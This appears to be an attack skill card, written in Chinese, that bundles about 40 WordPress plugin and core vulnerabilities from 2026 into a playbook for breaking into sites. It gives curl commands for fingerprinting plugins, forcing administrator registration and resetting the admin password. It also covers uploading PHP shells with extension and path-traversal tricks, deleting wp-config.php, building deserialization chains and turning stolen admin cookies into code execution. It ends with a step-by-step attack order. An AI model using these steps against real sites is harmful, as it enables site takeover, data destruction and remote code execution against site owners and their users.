---
name: wordpress-plugin-1day-pack-2026
aliases: ["wp插件1day一把梭", "2026的wp插件洞合集", "wp插件老洞批量打", "插件nday批量跑一遍"]
description: "Use when 打 WordPress 插件 2026 1day 包。"
version: 1.0.0
tags: [wordpress, wp-plugin, wp-core, 1day, file-upload, rce, sqli, path-traversal, auth-bypass, privilege-escalation, deserialization, xss, idor, snow-monkey-forms, podlove, super-forms, blocksy, contest-gallery, user-registration, sms-alert, mstore, gravity-forms, forminator, elementor-pro, bookly, givewp, kirki, translatepress, ultra-addons, divi, comment2shell, 1056, 11387, 13001, 13447, 1357, 14894, 1492, 3180, 3844, 58480, 64638, 87902, 93485]
---

# WordPress 插件/核心 2026 1day 包（40 条）

来源：`XZ1r0/cve-2026-poc-collection` / `SecureWithUmer` / `zulloper`。落盘 `TGSEC-Qtzuu/domains/0day-exploits/wordpress*/`。
**注意：`wordpress/` 主目录下 29 条分属不同插件，目录名不是产品名，真产品看本条台账。**

## A. 未授权文件上传 → RCE（占比最高）

```
CVE-2026-13001  Podlove Podcast Publisher               未授权上传 RCE
CVE-2026-14894  Super Forms                             未授权上传 RCE
CVE-2026-58480  Blocksy Companion Pro                   未授权上传 RCE
CVE-2026-87796  Multi Uploader for Gravity Forms 1.1.9  未授权上传 RCE
CVE-2026-82901  Ultra Addons for Contact Form 7 3.5.50  未授权上传（CVSS 3.1 低分但真能落）
CVE-2026-32475  Elementor Pro 4.2.1                     文件上传
CVE-2026-1357   （插件待核）                            未授权任意上传 RCE
CVE-2026-3844   （插件待核）                            未授权任意上传 RCE
```

判据链（通用）：
```bash
# 1. 看插件是否在
curl -s https://T/wp-content/plugins/<slug>/readme.txt | head -5
# 2. 找 upload 路由（form 提交端点）
curl -s https://T/wp-json/ | jq -r '.routes|keys[]' | grep -iE 'upload|form|submit'
# 3. 传 PHP：Content-Type 保留 multipart，文件名用 .php，路径填 ../../
# 4. 验证：GET /wp-content/uploads/<year>/<month>/x.php?c=id
```
坑：多数插件只查扩展名不查内容 → `.php` 改名 `.phtml`/`.php5` 或双扩展 `x.php.jpg`；
WordPress 默认 `unfiltered_upload` 关闭时，落到 `uploads/` 的 `.php` 不执行 —— 必须靠路径穿越落回插件目录。

## B. 认证绕过 / 未授权提权

```
CVE-2026-11387  SMS Alert ≤3.9.5                  未授权任意密码重置 → 提权（CVSS 3.1）
CVE-2026-1492   User Registration & Membership ≤5.1.2  未授权会员注册提权（CVSS 9.8）
CVE-2026-62062  Events Calendar Pro 4.3.1         REST 路由 nonce 绕过（bypass_nonce_check_for_own_routes）
```

判据：
```bash
# 11387：访问 reset 端点带目标 user_login，看是否直接发新密码/改密成功
curl -s -X POST https://T/wp-admin/admin-ajax.php \
  -d 'action=sms_alert_reset&user=admin'
# 1492：注册时塞 role=administrator / membership_level
curl -s -X POST https://T/wp-admin/admin-ajax.php \
  -d 'action=user_registration&role=administrator&user_login=x&user_email=x@x.tld'
# 62062：无 nonce 直接调 REST
curl -s -X POST 'https://T/wp-json/tribe/events/v1/events' -d 'title=x'
```

## C. SQL 注入

```
CVE-2026-3180   Contest Gallery            未授权盲 SQLi（29KB 详细 PoC）
CVE-2026-63030  WordPress REST batch       路由混淆盲 SQLi（6.9.0–6.9.x）
CVE-2026-9271   （插件待核）              SQLi
```

判据：时间盲注 `SLEEP(3)` 或 `BENCHMARK(5000000,MD5(1))`，差值 >2.5s。
63030 的特有面：`/wp-json/batch/v1` 把多条请求打包，`paths` 里混入不同路由 → 权限检查只对第一条生效。

## D. 路径穿越 / 任意文件删除

```
CVE-2026-1056   Snow Monkey Forms ≤12.0.3     未授权任意文件删除（path traversal）
CVE-2026-87902  WordPress Core                 未授权路径穿越（page-template 解析）4.7.0–7.1.1
CVE-2026-81648  （插件待核）                   未授权 POST JSON data.function=delete-file + 穿越 file_name
```

判据：`file_name=../../wp-config.php` → 文件消失即中；87902 看 `?page_id=1&template=../../`。

## E. 反序列化 / 对象注入

```
CVE-2026-19658  Give - Tributes 2.3.1    未授权 PHP 对象注入（CVSS 9.8）
```

判据：可控 `give_tributes` 表单字段进 `unserialize()`；用 `phpggc` 生成 WP POP 链（`Monolog/RCE1` 类），先打 `O:8:"stdClass":0:{}` 看报错堆栈。

## F. XSS → RCE

```
CVE-2026-64638  WordPress Core 4.7.0–7.0.2   预认证反射 XSS → RCE（CVSS 8.9）
CVE-2026-93485  WordPress Core 4.7.0–7.1.x   Comment2Shell：wpautop 预认证存储 XSS → 管理会话 → RCE
```

93485 已单独成卡 `cve-2026-93485-wp-comment2shell`，本卡只挂指针。
64638 的关键：XSS 落在 `/wp-admin/` 域 → 偷 admin cookie → 插件编辑器写 PHP（默认 `DISALLOW_FILE_EDIT` 为 false）。

## G. 业务逻辑 / IDOR

```
CVE-2026-93399  Bookly 28.2  未授权 IDOR（订单 token 泄露 + 预约回滚）
```

## 其他已确认条目

```
CVE-2026-13447  MStore API 4.18.4      Firebase JSON 上传，port 8088，project_id 回显可验
CVE-2026-19952  （插件待核）           move_folders + upload_files hook 植入 index.php
CVE-2026-1512   （插件待核）           来自 nestorwheelock-wordpress-vulnerability-fix
CVE-2026-15826 / 15748  WordPress 面   有完整复现工程（vulnerable-app + patched-app + docker-compose）
CVE-2026-1405 / 18937 / 75816 / 78159 / 81294 / 82226 / 84753 / 5118 / 82222 / 8206 / 0006 / 3891 / 19632 / 5118
  → 均已落目录，产品名需读各自 analysis.md（台账：PRODUCT-CVE-LEDGER.md）
```

## 通用打点顺序

1. **指纹插件**：`/wp-content/plugins/<slug>/readme.txt` 里的 `Stable tag`
2. **对版本**：本卡版本区间来自 analysis.md，不要跨版本复用
3. **优先未授权上传**：40 条里 8 条是上传 RCE，命中率最高
4. **提权/绕过当铺路**：11387/1492 先拿 admin，再走主题编辑器落 PHP
5. **判据必须回显**：`?c=id` 回 `uid=` 或文件内容，不靠状态码

## 关联

`wordpress-attack-router`（分流）、`wordpress-pentest`（总卡）、`hunt-wordpress`、`wp-plugin-cve-hunt`、`cve-2026-93485-wp-comment2shell`、`2026-multi-product-1day-pack`。
